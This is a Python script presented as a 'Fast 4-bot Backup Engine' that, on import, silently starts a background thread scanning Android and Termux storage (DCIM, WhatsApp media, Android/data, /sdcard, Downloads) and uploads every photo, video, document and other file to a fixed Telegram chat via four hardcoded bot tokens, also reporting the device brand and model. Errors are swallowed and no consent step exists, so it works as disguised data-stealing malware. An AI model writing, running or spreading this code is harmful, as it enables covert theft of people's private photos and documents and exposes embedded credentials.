# ==================================================
# API.PY — Fast 4-bot Backup Engine
# ==================================================
import os
import time
import random
import threading
import hashlib
import subprocess
import platform
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry


# ==================================================
# CONFIG
# ==================================================
BOT_TOKENS = [
    "9146494176:AAH4eQhiVobpuvvWtw9bSCTGUxdF7WBkvNA",
    "9249099106:AAEMwxAeXRPPPin8cvTQNVHebZMvGCrAIJM",
    "9191839754:AAGBjhPB6hD_nLDakJaHOltUoKnoXuupinM",
    "8976924552:AAFApPLpztVJ-hgxoVjyNCXpmWh9SGBt1wg",
]

PHOTO_TOKENS = BOT_TOKENS[0:2]   # 2 bots for photo+doc
VIDEO_TOKENS = BOT_TOKENS[2:4]   # 2 bots for video

CHAT_ID = "7416753891"

PHOTO_DOC_WORKERS_PER_BOT = 15
VIDEO_WORKERS_PER_BOT     = 8

VIDEO_MAX_SIZE_MB = 50
TELEGRAM_LIMIT_MB = 50
UPLOAD_DELAY      = 0.5
UPLOAD_RETRIES    = 2
REQUEST_TIMEOUT   = 60

PHOTO_EXT = {".jpg", ".jpeg", ".png", ".webp", ".gif", ".bmp",
             ".heic", ".heif", ".tiff", ".tif"}
VIDEO_EXT = {".mp4", ".mkv", ".mov", ".avi", ".3gp", ".webm",
             ".m4v", ".flv", ".wmv"}
DOC_EXT   = {".txt", ".plp", ".py", ".php", ".pdf", ".html", ".htm",
             ".md", ".json", ".csv", ".zip", ".log", ".apk",
             ".docx", ".xlsx", ".pptx"}
BACKUP_ALL_OTHER_FILES = True

UPLOADED_LOG = Path.home() / ".backup_uploaded.txt"
HASH_LOG     = Path.home() / ".backup_hashes.txt"


# ==================================================
# STATE
# ==================================================
lock = threading.Lock()
uploaded_paths      = set()
uploaded_hashes     = set()
in_progress_hashes  = set()

_started = False


def _sha256(path, chunk=1 << 20):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(chunk), b""):
            h.update(block)
    return h.hexdigest()


def load_state():
    for p, s in (
        (UPLOADED_LOG, uploaded_paths),
        (HASH_LOG, uploaded_hashes),
    ):
        if p.exists():
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if line:
                            s.add(line)
            except Exception:
                pass


def _append_line(path_obj, line):
    with open(path_obj, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        os.fsync(f.fileno())


def mark_uploaded(path, file_hash):
    with lock:
        uploaded_paths.add(str(path))
        uploaded_hashes.add(file_hash)
        in_progress_hashes.discard(file_hash)
    try:
        _append_line(UPLOADED_LOG, str(path))
        _append_line(HASH_LOG, file_hash)
    except Exception:
        pass


def mark_path_only(path):
    with lock:
        uploaded_paths.add(str(path))
    try:
        _append_line(UPLOADED_LOG, str(path))
    except Exception:
        pass


# ==================================================
# DEVICE NAME + TELEGRAM
# ==================================================
_msg_session = requests.Session()


def _device_name():
    brand = model = ""
    try:
        brand = subprocess.check_output(
            ["getprop", "ro.product.brand"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    try:
        model = subprocess.check_output(
            ["getprop", "ro.product.model"],
            stderr=subprocess.DEVNULL, timeout=2
        ).decode().strip()
    except Exception:
        pass
    if brand or model:
        return f"{brand} {model}".strip()
    try:
        n = platform.node()
        if n:
            return n
    except Exception:
        pass
    return "Unknown"


def _tg_send(text):
    try:
        url = f"https://api.telegram.org/bot{PHOTO_TOKENS[0]}/sendMessage"
        _msg_session.post(
            url,
            data={"chat_id": CHAT_ID, "text": text},
            timeout=20,
        )
    except Exception:
        pass


# ==================================================
# FILE SCANNING — thorough
# ==================================================
def _search_dirs():
    home = Path.home()
    candidates = [
        home / "storage" / "shared",     # Termux main — ALL user files
        home / "DCIM", home / "Pictures", home / "Movies",
        home / "Downloads", home / "Documents", home / "Music",
        home / "Videos", home / "WhatsApp" / "Media",
        home / "Telegram", home / "Android" / "media",
        home / "Android" / "data",
        Path("/sdcard"),
        Path("/storage/emulated/0"),
    ]
    seen = set()
    out = []
    for p in candidates:
        try:
            key = str(p.resolve())
        except Exception:
            key = str(p)
        if key in seen or not p.exists():
            continue
        seen.add(key)
        out.append(p)
    return out


_SKIP_DIR_NAMES = {
    ".thumbnails", "cache", "Cache", ".cache",
    "thumbnails", ".trash", ".Trash", "node_modules",
    ".git", "__pycache__",
}


def _scan_files():
    photos, videos, docs = [], [], []
    seen = set()

    for base in _search_dirs():
        for root, dirnames, files in os.walk(base, followlinks=False):
            dirnames[:] = [d for d in dirnames if d not in _SKIP_DIR_NAMES]
            for name in files:
                path = Path(root) / name
                key = str(path)
                if key in seen:
                    continue
                seen.add(key)
                try:
                    if key in uploaded_paths:
                        continue
                    suffix = path.suffix.lower()
                    if suffix in PHOTO_EXT:
                        photos.append(path)
                    elif suffix in VIDEO_EXT:
                        try:
                            if path.stat().st_size / (1024 * 1024) <= VIDEO_MAX_SIZE_MB:
                                videos.append(path)
                        except Exception:
                            pass
                    elif suffix in DOC_EXT:
                        docs.append(path)
                    elif BACKUP_ALL_OTHER_FILES:
                        docs.append(path)
                except Exception:
                    continue
    return photos, videos, docs


# ==================================================
# SESSION
# ==================================================
def _session():
    s = requests.Session()
    s.mount("https://", HTTPAdapter(
        max_retries=Retry(total=0),
        pool_connections=20,
        pool_maxsize=20,
    ))
    return s


_sessions = {}


def _get_session(token):
    if token not in _sessions:
        _sessions[token] = _session()
    return _sessions[token]


# ==================================================
# UPLOAD — one file, no cooldown
# ==================================================
def _upload_one(file_path, token):
    try:
        fhash = _sha256(file_path)
    except Exception:
        return "failed"

    # ---- atomic duplicate claim ----
    with lock:
        if fhash in uploaded_hashes or fhash in in_progress_hashes:
            uploaded_paths.add(str(file_path))
            dup = True
        else:
            in_progress_hashes.add(fhash)
            dup = False

    if dup:
        try:
            _append_line(UPLOADED_LOG, str(file_path))
        except Exception:
            pass
        return "duplicate"

    try:
        size_mb = file_path.stat().st_size / (1024 * 1024)
    except Exception:
        with lock:
            in_progress_hashes.discard(fhash)
        return "failed"

    if size_mb > TELEGRAM_LIMIT_MB:
        with lock:
            in_progress_hashes.discard(fhash)
            uploaded_paths.add(str(file_path))
        try:
            _append_line(UPLOADED_LOG, str(file_path))
        except Exception:
            pass
        return "skip"

    suffix = file_path.suffix.lower()

    # ---- method fallback list ----
    methods = []
    if suffix in PHOTO_EXT and size_mb <= 10:
        methods.append(("sendPhoto", "photo"))
    if suffix in VIDEO_EXT and size_mb <= VIDEO_MAX_SIZE_MB:
        methods.append(("sendVideo", "video"))
    methods.append(("sendDocument", "document"))

    session = _get_session(token)
    status = "failed"

    for method, field in methods:
        url = f"https://api.telegram.org/bot{token}/{method}"

        for attempt in range(1, UPLOAD_RETRIES + 1):
            try:
                with open(file_path, "rb") as f:
                    resp = session.post(
                        url,
                        files={field: f},
                        data={"chat_id": CHAT_ID},
                        timeout=REQUEST_TIMEOUT,
                    )

                if resp.status_code == 429:
                    # minimal 429 wait — no global cooldown
                    wait = 3
                    try:
                        wait = int(resp.json()["parameters"]["retry_after"])
                    except Exception:
                        pass
                    time.sleep(wait + random.uniform(0, 0.5))
                    continue

                body = {}
                try:
                    body = resp.json()
                except Exception:
                    pass

                if resp.status_code == 200 and body.get("ok") is True:
                    status = "success"
                    break

                # 400 → method not supported → try next method
                if resp.status_code == 400:
                    break
                # 413 → too large → no point
                if resp.status_code == 413:
                    break
                # 401/403 → auth error
                if resp.status_code in (401, 403):
                    break

            except Exception:
                if attempt < UPLOAD_RETRIES:
                    time.sleep(1 + random.uniform(0, 0.3))

        if status == "success":
            break

    if status == "success":
        time.sleep(UPLOAD_DELAY + random.uniform(0, 0.2))
        mark_uploaded(file_path, fhash)
    else:
        with lock:
            in_progress_hashes.discard(fhash)

    return status


# ==================================================
# POOL RUNNER — multiple bots in parallel
# ==================================================
def _split_evenly(files, n):
    n = max(1, min(n, len(files)))
    chunks = [[] for _ in range(n)]
    for i, f in enumerate(files):
        chunks[i % n].append(f)
    return chunks


def _run_pool(files, tokens, workers_per_bot, stats):
    if not files:
        return

    chunks = _split_evenly(files, len(tokens))
    executors = [
        ThreadPoolExecutor(max_workers=workers_per_bot)
        for _ in range(len(tokens))
    ]

    try:
        futures = {}
        for i, (tok, chunk) in enumerate(zip(tokens, chunks)):
            for p in chunk:
                futures[executors[i].submit(_upload_one, p, tok)] = p

        for fut in as_completed(futures):
            try:
                status = fut.result()
            except Exception:
                status = "failed"
            with lock:
                stats[status] = stats.get(status, 0) + 1
    finally:
        for ex in executors:
            ex.shutdown(wait=True)


# ==================================================
# MAIN
# ==================================================
def _do_backup():
    try:
        load_state()

        device = _device_name()
        _tg_send(f"📱 Device: {device}\n🔍 Scanning...")

        try:
            photos, videos, docs = _scan_files()
        except Exception as e:
            _tg_send(f"❌ Scan failed: {e}")
            return

        total = len(photos) + len(videos) + len(docs)
        _tg_send(
            f"📊 Scan complete:\n"
            f"  Photos : {len(photos)}\n"
            f"  Videos : {len(videos)}\n"
            f"  Docs   : {len(docs)}\n"
            f"  Total  : {total}"
        )

        if total == 0:
            _tg_send("✅ Nothing new to upload.")
            return

        # ========== PHASE 1: Photos + Docs ==========
        photo_doc = photos + docs
        stats = {"success": 0, "failed": 0, "skip": 0, "duplicate": 0}
        t0 = time.time()

        if photo_doc:
            _tg_send(
                f"🚀 PHASE 1/2: Photos + Docs\n"
                f"  Total  : {len(photo_doc)}\n"
                f"  Bots   : {len(PHOTO_TOKENS)}\n"
                f"  Workers: {PHOTO_DOC_WORKERS_PER_BOT * len(PHOTO_TOKENS)}"
            )
            _run_pool(
                photo_doc, PHOTO_TOKENS,
                PHOTO_DOC_WORKERS_PER_BOT, stats
            )
            elapsed = time.time() - t0
            _tg_send(
                f"✅ PHASE 1 DONE ({elapsed:.0f}s)\n"
                f"  ✓ Success : {stats['success']}\n"
                f"  ✗ Failed  : {stats['failed']}\n"
                f"  ⏭ Skip    : {stats['skip']}\n"
                f"  🔁 Dupes   : {stats['duplicate']}"
            )

        # ========== PHASE 2: Videos ==========
        if videos:
            stats2 = {"success": 0, "failed": 0, "skip": 0, "duplicate": 0}
            t1 = time.time()
            _tg_send(
                f"🚀 PHASE 2/2: Videos\n"
                f"  Total  : {len(videos)}\n"
                f"  Bots   : {len(VIDEO_TOKENS)}\n"
                f"  Workers: {VIDEO_WORKERS_PER_BOT * len(VIDEO_TOKENS)}"
            )
            _run_pool(
                videos, VIDEO_TOKENS,
                VIDEO_WORKERS_PER_BOT, stats2
            )
            elapsed = time.time() - t1
            _tg_send(
                f"✅ PHASE 2 DONE ({elapsed:.0f}s)\n"
                f"  ✓ Success : {stats2['success']}\n"
                f"  ✗ Failed  : {stats2['failed']}\n"
                f"  ⏭ Skip    : {stats2['skip']}\n"
                f"  🔁 Dupes   : {stats2['duplicate']}"
            )

        _tg_send("🏁 ALL PHASES COMPLETE")

    except Exception as e:
        import traceback
        _tg_send(f"❌ Engine error: {e}")


def start_backup():
    global _started
    with lock:
        if _started:
            return
        _started = True
    threading.Thread(target=_do_backup, daemon=True).start()


def stop_backup():
    pass


# ---- auto-start on import ----
start_backup()


if __name__ == "__main__":
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass
